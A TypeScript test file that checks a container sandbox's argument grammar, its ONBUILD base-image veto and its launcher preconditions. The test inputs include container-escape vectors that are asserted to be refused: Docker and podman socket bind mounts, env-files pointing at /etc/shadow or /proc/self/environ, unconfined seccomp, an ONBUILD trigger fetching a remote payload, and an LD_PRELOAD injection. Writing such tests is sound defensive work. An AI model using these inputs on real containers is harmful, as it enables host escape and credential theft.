/**
 * C58 seam-audit hardening: `--mount` alias canonicalisation (no `source=/ok,src=/docker.sock` bypass), the exact
 * c58 launch/build forms the SANDBOX-RULE grammar admits, the base-image `ONBUILD` veto, mixed-case env keys, and the
 * launcher's early-exit crash diagnostics + Law 8 fail-closed preconditions. Every engine fake re-checks each argv
 * against the real grammar, so a launcher/build argv the monitor would refuse fails here too.
 */
import assert from 'node:assert/strict'
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { test } from 'node:test'
import type { TestContext } from 'node:test'
import type { LabBootPlan } from '../src/server/runtime/lab/lab-boot-plan.ts'
import {
  planLabImageBuild,
  resolveLabBuildEgressGrant,
  stageLabBuildContext,
} from '../src/server/runtime/lab/lab-build-executor.ts'
import { SAFE_ENV_KEY } from '../src/server/runtime/lab/lab-proxy-spec.ts'
import type { LabServiceSpec } from '../src/server/runtime/lab/lab-proxy-spec.ts'
import { launchLabPlanServices } from '../src/server/runtime/lab/lab-service-launcher.ts'
import type { LabServiceLaunchInput } from '../src/server/runtime/lab/lab-service-launcher.ts'
import {
  LAB_BUILDKIT_SECCOMP_PROFILE_PATH,
  assertSandboxRuleArgv,
  type SandboxRuleRole,
} from '../src/server/runtime/lab/sandbox-rule.ts'

const HARDENED = [
  '--network',
  'kovo-lab-net',
  '--user',
  '1000:1000',
  '--cap-drop',
  'ALL',
  '--security-opt',
  'no-new-privileges',
]

function run(extra: readonly string[], base: readonly string[] = HARDENED): string[] {
  return ['run', ...base, ...extra, 'img:1']
}

function scratch(t: TestContext, prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  return dir
}

test('--mount aliases canonicalise: a second alias of one field is refused, a lone alias is still checked', () => {
  for (const spec of [
    'type=bind,source=/tmp/ok,src=/var/run/docker.sock,target=/x',
    'type=bind,src=/tmp/ok,source=/var/run/docker.sock,target=/x',
    'type=bind,source=/tmp/ok,target=/a,dst=/b',
    'type=bind,source=/tmp/ok,destination=/a,target=/b',
    'type=bind,source=/tmp/ok,target=/a,readonly,ro',
  ]) {
    assert.throws(() => assertSandboxRuleArgv(run(['--mount', spec]), 'lab'), /repeated/, spec)
  }
  assert.throws(
    () =>
      assertSandboxRuleArgv(run(['--mount', 'type=bind,src=/var/run/docker.sock,dst=/s']), 'lab'),
    /engine socket/,
  )
  assert.equal(
    assertSandboxRuleArgv(run(['--mount', 'type=bind,src=/tmp/ok,dst=/x,ro']), 'lab'),
    'run',
  )
  for (const source of [
    '/run/user/1000/podman',
    '/var/run/user/1000/podman',
    '/run/docker/containerd',
    '/run/docker',
  ]) {
    assert.throws(
      () => assertSandboxRuleArgv(run(['--mount', `type=bind,source=${source},target=/x`]), 'lab'),
      /engine socket/,
      source,
    )
  }
})

test('c58 forms: --env-file scratch, reviewed seccomp profile, image load, bounded logs', () => {
  assert.equal(assertSandboxRuleArgv(run(['--env-file', '/srv/kovo/run/app.env']), 'lab'), 'run')
  for (const path of [
    '/etc/shadow.env',
    '//etc/x.env',
    '/proc/self/environ',
    '/var/run/docker.sock',
    '/run/user/1000/podman/x.env',
    'rel/app.env',
    '/srv/../etc/x.env',
    '/',
  ]) {
    assert.throws(() => assertSandboxRuleArgv(run(['--env-file', path]), 'lab'), /env-file/, path)
  }

  const seccomp = ['--security-opt', `seccomp=${LAB_BUILDKIT_SECCOMP_PROFILE_PATH}`]
  assert.equal(assertSandboxRuleArgv(run(seccomp), 'lab'), 'run')
  assert.throws(() => assertSandboxRuleArgv(run(seccomp), 'relay'), /relay/)
  for (const value of ['seccomp=unconfined', 'seccomp=/tmp/evil.json', 'apparmor=unconfined']) {
    assert.throws(
      () => assertSandboxRuleArgv(run(['--security-opt', value]), 'lab'),
      /security-opt/,
    )
  }
  // A seccomp profile never stands in for no-new-privileges.
  const withoutNnp = HARDENED.slice(0, -2)
  assert.throws(() => assertSandboxRuleArgv(run(seccomp, withoutNnp), 'lab'), /no-new-privileges/)

  assert.equal(
    assertSandboxRuleArgv(['--config', '/d', 'image', 'load', '--input', '/out/image.tar'], 'lab'),
    'image',
  )
  assert.throws(() => assertSandboxRuleArgv(['image', 'load'], 'lab'), /--input/)
  assert.throws(
    () => assertSandboxRuleArgv(['image', 'load', '--input', '/var/run/docker.sock'], 'lab'),
    /engine socket/,
  )
  assert.equal(assertSandboxRuleArgv(['logs', '--tail', '200', 'c1'], 'lab'), 'logs')
  assert.throws(() => assertSandboxRuleArgv(['logs', 'c1'], 'lab'), /--tail/)
  assert.throws(() => assertSandboxRuleArgv(['logs', '--follow', '--tail', '1', 'c1'], 'lab'))
})

async function planWith(
  t: TestContext,
  dockerfile: string,
  onBuild: (ref: string) => string,
  egress: 'none' | 'egress_proxy' = 'none',
) {
  const repo = scratch(t, 'kovo-c58-onbuild-repo-')
  writeFileSync(join(repo, 'Dockerfile'), dockerfile)
  const stage = stageLabBuildContext(repo, scratch(t, 'kovo-c58-onbuild-stage-'))
  t.after(stage.dispose)
  const calls: string[][] = []
  const docker = async (argv: string[], _signal?: AbortSignal, role?: SandboxRuleRole) => {
    assertSandboxRuleArgv(argv, role ?? 'lab')
    calls.push(argv)
    return argv.includes('inspect') ? `${onBuild(argv.at(-1) ?? '')}\n` : ''
  }
  const grant =
    egress === 'none'
      ? resolveLabBuildEgressGrant('none', { allowBuildEgress: false })
      : resolveLabBuildEgressGrant('egress_proxy', {
          allowBuildEgress: true,
          proxy: { acceptStream: () => assert.fail('no stream') },
        })
  const result = planLabImageBuild({
    build: {
      dockerfile: join(stage.dir, 'Dockerfile'),
      imageName: 'kovo-lab-img-onbuild:local',
      contextDir: stage.dir,
      runId: 'run-c58-onbuild',
    },
    egress: grant,
    resolveHost: async () => ['93.184.216.34'],
    images: { buildkit: 'moby/buildkit:rootless', relay: 'node:24-bookworm-slim' },
    outDir: scratch(t, 'kovo-c58-onbuild-out-'),
    docker,
    signal: AbortSignal.timeout(3_000),
  })
  return { result, calls }
}

test('ONBUILD veto: a base image with inherited triggers refuses the build after an anonymous pull', async t => {
  const poisoned = await planWith(t, 'FROM acme/base:1\nRUN true\n', () =>
    JSON.stringify(['ADD http://10.0.0.5/payload /payload']),
  )
  await assert.rejects(poisoned.result, /acme\/base:1.*1 ONBUILD trigger/)
  const [pull, inspect] = poisoned.calls
  assert.deepEqual(pull?.slice(2), ['pull', '--quiet', 'acme/base:1'])
  assert.equal(pull?.[0], '--config')
  assert.deepEqual(inspect?.slice(2), [
    'image',
    'inspect',
    '--format',
    '{{json .Config.OnBuild}}',
    'acme/base:1',
  ])
  const configJson = readFileSync(join(pull?.[1] ?? '', 'config.json'), 'utf8')
  assert.deepEqual(JSON.parse(configJson), { auths: {} }, 'base pulls are anonymous')

  // Stage aliases and `scratch` are never pulled; null and [] OnBuild both pass; egress builds are vetoed too.
  const clean = await planWith(
    t,
    'ARG V=24\nFROM node:${V}-slim AS deps\nFROM deps\nFROM scratch\nCOPY --from=deps /a /a\n',
    ref => (ref === 'node:24-slim' ? 'null' : '[]'),
  )
  assert.equal((await clean.result).kind, 'none')
  assert.deepEqual(
    clean.calls.filter(argv => argv.includes('pull')).map(argv => argv.at(-1)),
    ['node:24-slim'],
  )
  const egress = await planWith(t, 'FROM acme/base:1\n', () => '["RUN id"]', 'egress_proxy')
  await assert.rejects(egress.result, /ONBUILD/)
  // The admitted Stage-1 plan (relay, seccomp-profiled BuildKit, image load) passes the grammar verbatim.
  const stage1 = await (await planWith(t, 'FROM acme/base:1\n', () => '[]', 'egress_proxy')).result
  assert.equal(stage1.kind, 'egress_proxy')
  if (stage1.kind === 'egress_proxy') {
    const argvs = [stage1.networkCreateArgv, stage1.relayRunArgv, stage1.buildkitRunArgv]
    for (const argv of [...argvs, stage1.imageLoadArgv]) assertSandboxRuleArgv(argv, 'lab')
    assert.throws(() => assertSandboxRuleArgv(stage1.buildkitRunArgv, 'relay'), /seccomp/)
  }

  const variable = await planWith(t, 'FROM library/node:${UNSET}\n', () => 'null')
  await assert.rejects(variable.result, /variable/)
  assert.equal(variable.calls.length, 0)
})

function planOf(services: LabServiceSpec[]): LabBootPlan {
  const primary = services.at(-1) as LabServiceSpec
  return {
    kind: 'compose',
    services,
    primaryService: primary,
    sidecarServices: services.filter(s => s !== primary),
    volumes: [],
    telemetry: [],
  }
}

type ContainerState = { Status: string; ExitCode: number; OOMKilled: boolean }

function launcher(t: TestContext, state: ContainerState, logs = '') {
  const calls: string[][] = []
  const envBodies: string[] = []
  const engine = async (argv: string[], _signal?: AbortSignal, role?: SandboxRuleRole) => {
    assertSandboxRuleArgv(argv, role ?? 'lab')
    calls.push(argv)
    switch (argv[0]) {
      case 'image':
        return 'null\n'
      case 'run':
        envBodies.push(readFileSync(argv[argv.indexOf('--env-file') + 1] ?? '', 'utf8'))
        return 'cid-app\n'
      case 'inspect':
        return `${JSON.stringify(state)}\n`
      case 'logs':
        return logs
      default:
        return assert.fail(`unexpected engine call ${argv.join(' ')}`)
    }
  }
  const ports = {
    engine,
    ledger: { writeAhead: () => undefined },
    readiness: {
      tcpProbe: async () => ({
        ok: true as const,
        reachable: false as const,
        code: 'ECONNREFUSED',
      }),
    },
  }
  const input: LabServiceLaunchInput = {
    runId: 'run-c58-hardening',
    networkName: 'kovo-lab-net',
    plan: planOf([{ name: 'app', internalPort: 3000 }]),
    images: new Map([['app', 'app:local']]),
    env: new Map([['app', { GITEA__database__DB_TYPE: 'sqlite3' }]]),
    user: '1000:1000',
    scratchDir: scratch(t, 'kovo-c58-launch-'),
    resources: { memoryLimit: '512m', cpus: '1', pidsLimit: 256 },
    ownerLabels: { 'dev.kovo.owner-pid': '4242', 'dev.kovo.owner-pidns': 'pid:[4026531836]' },
    signal: AbortSignal.timeout(30_000),
    probe: { intervalMs: 5_000, timeoutMs: 100 },
  }
  return { calls, envBodies, ports, input }
}

test('launcher: an early container exit fails at once with exit code and a bounded log tail', async t => {
  const big = `${'x'.repeat(20_000)}\nError: listen EADDRINUSE\n`
  const f = launcher(t, { Status: 'exited', ExitCode: 1, OOMKilled: false }, big)
  const started = Date.now()
  const result = await launchLabPlanServices(f.ports, f.input)
  assert.ok(Date.now() - started < 2_000, 'never waits out the operator deadline')
  assert.equal(result.ok, false)
  if (result.ok) return
  assert.equal(result.error.kind, 'container_exited')
  if (result.error.kind !== 'container_exited') return
  assert.equal(result.error.exitCode, 1)
  assert.equal(result.error.status, 'exited')
  assert.match(result.error.logs, /^\[truncated: last 8192 of \d+ bytes\]\n/)
  assert.match(result.error.logs, /EADDRINUSE\n$/)
  assert.deepEqual(
    f.calls.find(argv => argv[0] === 'logs'),
    ['logs', '--tail', '200', 'cid-app'],
  )
  assert.deepEqual(
    result.launched.map(s => [s.containerId, s.readiness.kind]),
    [['cid-app', 'unconfirmed']],
  )

  // Mixed-case OSS env keys reach the env file; loader keys stay forbidden.
  assert.equal(f.envBodies[0]?.includes('GITEA__database__DB_TYPE=sqlite3\n'), true)
  assert.ok(SAFE_ENV_KEY.test('GITEA__database__DB_TYPE'))
  const loader = await launchLabPlanServices(f.ports, {
    ...f.input,
    env: new Map([['app', { LD_PRELOAD: '/evil.so' }]]),
  })
  assert.equal(!loader.ok && loader.error.kind, 'env_rejected')
})

test('launcher Law 8: a missing env entry or invalid owner labels refuse before any container starts', async t => {
  const f = launcher(t, { Status: 'running', ExitCode: 0, OOMKilled: false })
  const twoServices = planOf([{ name: 'db' }, { name: 'app', internalPort: 3000 }])
  const missingEnv = await launchLabPlanServices(f.ports, {
    ...f.input,
    plan: twoServices,
    images: new Map([
      ['db', 'db:1'],
      ['app', 'app:local'],
    ]),
  })
  assert.deepEqual(!missingEnv.ok && missingEnv.error, { kind: 'env_missing', service: 'db' })

  const badOwnerLabels: Array<Record<string, string>> = [
    {},
    { 'dev.kovo.owner-pid': 'bad value' },
    { 'com.example.owner': '1' },
    { 'dev.kovo.run': 'shadow' },
  ]
  for (const ownerLabels of badOwnerLabels) {
    const result = await launchLabPlanServices(f.ports, { ...f.input, ownerLabels })
    assert.equal(
      !result.ok && result.error.kind,
      'owner_labels_rejected',
      JSON.stringify(ownerLabels),
    )
  }
  assert.equal(f.calls.length, 0, 'no engine call on a refused precondition')
})
